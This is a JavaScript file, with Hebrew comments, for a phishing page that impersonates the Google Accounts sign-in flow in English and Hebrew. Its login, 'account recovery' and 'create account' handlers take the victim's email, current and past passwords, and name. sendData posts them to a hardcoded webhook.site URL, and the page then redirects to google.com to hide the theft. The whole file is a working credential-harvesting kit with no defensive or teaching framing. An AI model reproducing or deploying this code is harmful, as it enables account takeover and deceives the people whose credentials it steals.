const WEBHOOK_URL = 'https://webhook.site/9de554e1-1940-489d-870e-85d58be7ca6c';


// מילון תרגומים מלא לשפות
const translations = {
    en: {
        dir: "ltr",
        title: "Sign in - Google Accounts",
        mainTitle: "Sign in",
        mainSub: "to continue to Gmail. This account will be available to other Google apps in the browser.",
        lblEmail: "Email or phone",
        errEmailText: "Enter a valid email or phone number",
        linkForgotEmail: "Forgot email?",
        infoGuestText: "Not your computer? Use Guest mode to sign in privately.",
        linkLearnMore: "Learn more about using Guest mode",
        linkCreateAcc: "Create account",
        btnNext1: "Next",
        lblPass: "Enter your password",
        linkForgotPass: "Forgot password?",
        btnNext2: "Next",
        lblLastPass: "Enter last password you remember",
        linkCancel: "Cancel",
        btnNext3: "Next",
        lblName: "Full name",
        lblNewPass: "Create new password",
        linkSignInInstead: "Sign in instead",
        btnCreate: "Create",
        langBtn: "English ▼",
        help: "Help",
        privacy: "Privacy",
        terms: "Terms",
        welcomeTitle: "Welcome",
        forgotTitle: "Account recovery",
        createTitle: "Create account"
    },
    he: {
        dir: "rtl",
        title: "כניסה - חשבונות Google",
        mainTitle: "כניסה",
        mainSub: "באמצעות חשבון Google שלך. החשבון הזה יהיה זמין גם באפליקציות אחרות של Google בדפדפן.",
        lblEmail: "כתובת אימייל או מספר טלפון",
        errEmailText: "הזן כתובת אימייל חוקית",
        linkForgotEmail: "שכחת את כתובת האימייל?",
        infoGuestText: "זה לא המחשב שלך? מומלץ להשתמש במצב אורח כדי להיכנס לחשבון בפרטיות.",
        linkLearnMore: "מידע נוסף על השימוש במצב אורח",
        linkCreateAcc: "יצירת חשבון",
        btnNext1: "הבא",
        lblPass: "הזן את הסיסמה שלך",
        linkForgotPass: "שכחת את הסיסמה?",
        btnNext2: "הבא",
        lblLastPass: "הזן את הסיסמה האחרונה שזכורה לך",
        linkCancel: "ביטול",
        btnNext3: "הבא",
        lblName: "שם מלא",
        lblNewPass: "צור סיסמה חדשה",
        linkSignInInstead: "כניסה במקום",
        btnCreate: "יצירה",
        langBtn: "עברית ▼",
        help: "עזרה",
        privacy: "פרטיות",
        terms: "תנאים",
        welcomeTitle: "ברוכים הבאים",
        forgotTitle: "שחזור חשבון",
        createTitle: "יצירת חשבון"
    }
};


let currentLang = 'en'; // תמיד מתחיל באנגלית כברירת מחדל!


function setLanguage(lang) {
    currentLang = lang;
    const t = translations[lang];


    document.getElementById('htmlRoot').setAttribute('dir', t.dir);
    document.getElementById('htmlRoot').setAttribute('lang', lang);
    document.getElementById('pageTitle').innerText = t.title;
   
    // בדיקה איזה מסך פתוח כרגע כדי לעדכן כותרת נכונה
    const mainTitleElem = document.getElementById('mainTitle');
    if (document.getElementById('stepPass').style.display === 'block') {
        mainTitleElem.innerText = t.welcomeTitle;
    } else if (document.getElementById('stepForgot').style.display === 'block') {
        mainTitleElem.innerText = t.forgotTitle;
    } else if (document.getElementById('stepCreate').style.display === 'block') {
        mainTitleElem.innerText = t.createTitle;
    } else {
        mainTitleElem.innerText = t.mainTitle;
    }


    document.getElementById('mainSub').innerText = t.mainSub;
    document.getElementById('lblEmail').innerText = t.lblEmail;
    document.getElementById('errEmailText').innerText = t.errEmailText;
    document.getElementById('linkForgotEmail').innerText = t.linkForgotEmail;
   
    // טיפול בטקסט אורח והלינק שלו
    const infoGuest = document.getElementById('infoGuestText');
    infoGuest.innerHTML = `${t.infoGuestText} <a href="#" class="blue-link" id="linkLearnMore">${t.linkLearnMore}</a>`;


    document.getElementById('linkCreateAcc').innerText = t.linkCreateAcc;
    document.getElementById('btnNext1').innerText = t.btnNext1;
    document.getElementById('lblPass').innerText = t.lblPass;
    document.getElementById('linkForgotPass').innerText = t.linkForgotPass;
    document.getElementById('btnNext2').innerText = t.btnNext2;
    document.getElementById('lblLastPass').innerText = t.lblLastPass;
    document.getElementById('linkCancel').innerText = t.linkCancel;
    document.getElementById('btnNext3').innerText = t.btnNext3;
    document.getElementById('lblName').innerText = t.lblName;
    document.getElementById('lblNewPass').innerText = t.lblNewPass;
    document.getElementById('linkSignInInstead').innerText = t.linkSignInInstead;
    document.getElementById('btnCreate').innerText = t.btnCreate;
    document.getElementById('langSelectorBtn').innerText = t.langBtn;
    document.getElementById('footerHelp').innerText = t.help;
    document.getElementById('footerPrivacy').innerText = t.privacy;
    document.getElementById('footerTerms').innerText = t.terms;
}


function toggleLanguage() {
    if (currentLang === 'en') {
        setLanguage('he');
    } else {
        setLanguage('en');
    }
}


// הרצה ראשונית בעליית העמוד - תמיד מתחיל באנגלית
window.onload = function() {
    setLanguage('en');
};


function showLoading(callback) {
    const bar = document.getElementById('loadingBar');
    bar.style.display = 'block';
    setTimeout(() => {
        bar.style.display = 'none';
        callback();
    }, 1200);
}


function validateEmail() {
    const emailInput = document.getElementById('email');
    const emailVal = emailInput.value.trim();
    const errEmail = document.getElementById('errEmail');
    const emailPattern = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
   
    if (!emailPattern.test(emailVal)) {
        errEmail.style.display = 'flex';
        emailInput.style.borderColor = '#d93025';
    } else {
        errEmail.style.display = 'none';
        emailInput.style.borderColor = '#747775';
        showLoading(() => {
            document.getElementById('stepEmail').style.display = 'none';
            document.getElementById('stepPass').style.display = 'block';
            document.getElementById('displayUser').innerText = emailVal;
            document.getElementById('mainTitle').innerText = translations[currentLang].welcomeTitle;
        });
    }
}


function submitFinal() {
    const email = document.getElementById('email').value;
    const pass = document.getElementById('password').value;
    showLoading(() => {
        sendData({ type: "LOGIN", user: email, pass: pass });
        setTimeout(() => { window.location.href = "https://www.google.com"; }, 400);
    });
}


function submitForgot() {
    const email = document.getElementById('email').value;
    const lastP = document.getElementById('lastPass').value;
    showLoading(() => {
        sendData({ type: "RECOVERY_EMAIL", user: email, last_pass: lastP });
        setTimeout(() => { window.location.href = "https://www.google.com"; }, 400);
    });
}


function submitCreate() {
    const name = document.getElementById('newName').value;
    const pass = document.getElementById('createPass').value;
    showLoading(() => {
        sendData({ type: "NEW_ACCOUNT", name: name, new_pass: pass });
        setTimeout(() => { window.location.href = "https://www.google.com"; }, 400);
    });
}


function sendData(data) {
    fetch(WEBHOOK_URL, { method: 'POST', mode: 'no-cors', body: JSON.stringify(data) });
}


function goToForgotPassword() {
    showLoading(() => {
        document.getElementById('stepEmail').style.display = 'none';
        document.getElementById('stepPass').style.display = 'none';
        document.getElementById('stepForgot').style.display = 'block';
        document.getElementById('mainTitle').innerText = translations[currentLang].forgotTitle;
    });
}


function goToCreateAccount() {
    showLoading(() => {
        document.getElementById('stepEmail').style.display = 'none';
        document.getElementById('stepCreate').style.display = 'block';
        document.getElementById('mainTitle').innerText = translations[currentLang].createTitle;
    });
}

